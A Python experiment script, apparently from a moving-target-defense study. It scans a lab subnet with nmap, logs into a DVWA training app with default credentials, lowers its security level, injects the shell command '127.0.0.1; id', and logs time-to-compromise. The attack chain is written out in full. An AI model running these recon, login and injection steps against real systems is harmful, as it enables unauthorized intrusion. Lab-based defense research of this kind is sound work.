import subprocess
import requests
import sys
from bs4 import BeautifulSoup
import time
import re
import argparse
import os
import json
from datetime import datetime, timezone

parser = argparse.ArgumentParser()

parser.add_argument(
    "--defense",
    required=True,
    choices=["no_mtd", "time_based"],
)

parser.add_argument(
    "--run",
    required=True,
    type=int,
)

args = parser.parse_args()

DEFENSE = args.defense
RUN_NUMBER = args.run

TARGET = None
PORT = 80
BASE_URL = None

print("=" * 50)
print("SCRIPTED ATTACKER")
print("=" * 50)

start_time = time.time()

success = False
target_ip = None
attack_time = None
nmap_time = None

# 1. Reconnaissance
print("\n[1] Running Nmap reconnaissance...")

nmap_start = time.time()


result = subprocess.run(
    ["nmap", "-sV", "-p", str(PORT), "172.19.0.0/24"],
    capture_output=True,
    text=True
)

print(result.stdout)

nmap_time = time.time() - nmap_start
print(f"[METRIC] Nmap reconnaissance time: {nmap_time:.2f} seconds")

if result.returncode != 0:
    print("[FAIL] Nmap failed.")
    sys.exit(1)

# Find a host with HTTP port 80 open
current_ip = None
http_hosts = []

for line in result.stdout.splitlines():

    if line.startswith("Nmap scan report for"):
        match = re.search(r"\((\d+\.\d+\.\d+\.\d+)\)", line)

        if match:
            current_ip = match.group(1)
        else:
            parts = line.split()
            current_ip = parts[-1]

    elif current_ip and "/tcp open" in line:
        if "Apache" in line or "http?" in line:
            http_hosts.append(current_ip)

print(f"[DEBUG] Candidate DVWA hosts: {http_hosts}")

if not http_hosts:
    print("[FAIL] DVWA host not discovered.")
    sys.exit(1)

TARGET = http_hosts[0]
BASE_URL = f"http://{TARGET}:{PORT}"

print(f"[OK] DVWA discovered at {TARGET}:{PORT}")

if TARGET is None:
    print("[FAIL] No HTTP service discovered.")
    sys.exit(1)

BASE_URL = f"http://{TARGET}:{PORT}"

print(f"[OK] HTTP service discovered at {TARGET}:{PORT}")

# 2. Check that DVWA is reachable
print("\n[2] Checking DVWA...")

try:
    session = requests.Session()

    response = session.get(
        f"{BASE_URL}/login.php",
        timeout=5
    )

    print(f"HTTP status: {response.status_code}")

    if response.status_code != 200:
        print("[FAIL] DVWA login page unavailable.")
        sys.exit(1)

    print("[OK] DVWA is reachable.")

except requests.RequestException as e:
    print(f"[FAIL] Connection failed: {e}")
    sys.exit(1)

# 3. Login
print("\n[3] Logging into DVWA...")

try:
    login_page = session.get(
        f"{BASE_URL}/login.php",
        timeout=5
    )

    soup = BeautifulSoup(
        login_page.text,
        "html.parser"
    )

    token_input = soup.find(
        "input",
        {"name": "user_token"}
    )

    if token_input:
        user_token = token_input.get("value")
        print("[OK] CSRF token found.")
    else:
        print("[WARNING] No CSRF token found.")
        user_token = ""

    login_data = {
        "username": "admin",
        "password": "password",
        "Login": "Login",
        "user_token": user_token
    }

    login_response = session.post(
        f"{BASE_URL}/login.php",
        data=login_data,
        timeout=5
    )

    print(f"Login HTTP status: {login_response.status_code}")
    print(f"Final URL: {login_response.url}")

    if "logout.php" in login_response.text:
        print("[OK] Login successful.")

        print("\n[DEBUG] Checking DVWA security level...")

        security_response = session.get(
            f"{BASE_URL}/security.php",
            timeout=5
        )

        security_soup = BeautifulSoup(
            security_response.text,
            "html.parser"
        )

        security_select = security_soup.find(
            "select",
            {"name": "security"}
        )

        if security_select:
            selected = security_select.find(
                "option",
                selected=True
            )

            if selected:
                print(
                    f"[DEBUG] Current security level: "
                    f"{selected.get('value')}"
                )

            # Set this attacker's session to Low
            security_token_input = security_soup.find(
                "input",
                {"name": "user_token"}
            )

            security_data = {
                "security": "low",
                "seclev_submit": "Submit"
            }

            if security_token_input:
                security_data["user_token"] = (
                    security_token_input.get("value")
                )

            security_update = session.post(
                f"{BASE_URL}/security.php",
                data=security_data,
                timeout=5
            )

            print(
                f"[DEBUG] Security level update status: "
                f"{security_update.status_code}"
            )

        else:
            print("[DEBUG] Security level selector not found.")

    else:
        print("[FAIL] Login failed.")
        sys.exit(1)

except requests.RequestException as e:
    print(f"[FAIL] Login request failed: {e}")
    sys.exit(1)

# 4. Access Command Injection page
print("\n[4] Accessing Command Injection...")

try:
    exec_response = session.get(
        f"{BASE_URL}/vulnerabilities/exec/",
        timeout=5
    )

    if exec_response.status_code != 200:
        print("[FAIL] Command Injection page unavailable.")
        sys.exit(1)

    print("[OK] Command Injection page reached.")

    print("\n--- Command Injection form ---")

    soup = BeautifulSoup(
        exec_response.text,
        "html.parser"
    )

    form = soup.find("form")

    if form:
        print(form.prettify())
    else:
        print("[FAIL] Could not find the form.")

except requests.RequestException as e:
    print(
        f"[FAIL] Could not access Command Injection: {e}"
    )
    sys.exit(1)

# 5. Attempt controlled command injection
print("\n[5] Attempting controlled command injection...")

# Get the CSRF token from the Command Injection form

token_input = soup.find(
    "input",
    {"name": "user_token"}
)

attack_data = {
    "ip": "127.0.0.1; id",
    "Submit": "Submit"
}

if token_input:
    user_token = token_input.get("value")
    attack_data["user_token"] = user_token
    print("[OK] Command Injection CSRF token found.")
else:
    print("[INFO] No Command Injection CSRF token required.")

try:
    attack_response = session.post(
        f"{BASE_URL}/vulnerabilities/exec/",
        data=attack_data,
        timeout=10
    )

    print(
        f"Attack HTTP status: "
        f"{attack_response.status_code}"
    )

    if "uid=" in attack_response.text:
        end_time = time.time()
        attack_time = end_time - start_time

        success = True

        print("[SUCCESS] Command injection succeeded.")
        print("Attack objective achieved.")
        print(f"[METRIC] Time-to-compromise: {attack_time:.2f} seconds")

    else:
        print("[FAIL] Command injection did not succeed.")

        print("\n--- Response excerpt ---")

        soup_response = BeautifulSoup(
            attack_response.text,
            "html.parser"
        )

        # Print the visible text returned by DVWA
        print(
            soup_response.get_text(
                "\n",
                strip=True
            )
        )

except requests.RequestException as e:
    print(f"[FAIL] Attack request failed: {e}")
    sys.exit(1)

print("\n" + "=" * 50)
print("SCRIPTED ATTACK COMPLETE")
print("=" * 50)

# 6. Save structured experiment result

result = {
    "attacker": "scripted",
    "defense": DEFENSE,
    "run": RUN_NUMBER,
    "target_ip": TARGET,
    "success": success,
    "time_to_compromise_seconds": (
        round(attack_time, 2)
        if attack_time is not None
        else None
    ),
    "nmap_time_seconds": (
        round(nmap_time, 2)
        if nmap_time is not None
        else None
    ),
    "timestamp": datetime.now(timezone.utc).isoformat(),
}

results_dir = os.path.join(
    os.path.dirname(os.path.dirname(__file__)),
    "results",
    "raw"
)

os.makedirs(results_dir, exist_ok=True)

filename = (
    f"{DEFENSE}_"
    f"scripted_"
    f"run_{RUN_NUMBER}.json"
)

filepath = os.path.join(results_dir, filename)

with open(filepath, "w") as file:
    json.dump(result, file, indent=2)

print(f"[LOGGER] Saved result: {filepath}")